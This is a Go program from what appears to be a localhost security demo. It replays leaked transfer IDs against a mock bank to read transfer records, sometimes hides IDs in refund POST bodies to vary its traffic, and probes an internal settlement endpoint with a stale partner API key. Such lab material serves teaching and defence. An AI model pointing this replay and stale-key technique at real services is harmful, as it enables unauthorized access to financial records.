// Command attacker replays a list of stolen transfer IDs against the demo bank.
// The bank's address is fixed to this computer, so it cannot be pointed at a real system.
package main

import (
	"flag"
	"fmt"
	"io"
	"log"
	"math/rand"
	"net/http"
	"os"
	"strings"
	"time"
)

const bank = "http://127.0.0.1:8080"

func main() {
	file := flag.String("ids", "leaked.txt", "file with one transfer ID per line")
	delay := flag.Duration("delay", 50*time.Millisecond, "wait between requests")
	probe := flag.Bool("probe", true, "also try an internal endpoint with an old partner key")
	flag.Parse()

	data, err := os.ReadFile(*file)
	if err != nil {
		log.Fatalf("%v (start the bank first, it creates this file)", err)
	}
	ids := strings.Fields(string(data))
	rand.Shuffle(len(ids), func(i, j int) { ids[i], ids[j] = ids[j], ids[i] })

	replies := map[int]int{}
	for i, id := range ids {
		var req *http.Request
		if i%10 == 9 { // sometimes hide the ID in a request body
			req, _ = http.NewRequest("POST", bank+"/refunds", strings.NewReader(`{"transfer_id":"`+id+`"}`))
		} else {
			req, _ = http.NewRequest("GET", bank+"/transfers/"+id, nil)
		}
		replies[send(req)]++
		fmt.Printf("\r%d of %d requests: %d records read, %d not found", i+1, len(ids), replies[200], replies[404])
		time.Sleep(*delay)
	}
	fmt.Println()

	if *probe {
		req, _ := http.NewRequest("POST", bank+"/internal/settlements/manual", nil)
		req.Header.Set("X-API-Key", "pk_old_partner")
		fmt.Printf("internal endpoint with an old key: %d\n", send(req))
	}
}

func send(req *http.Request) int {
	res, err := http.DefaultClient.Do(req)
	if err != nil {
		log.Fatalf("\n%v (is the bank running?)", err)
	}
	defer res.Body.Close()
	io.Copy(io.Discard, res.Body)
	return res.StatusCode
}
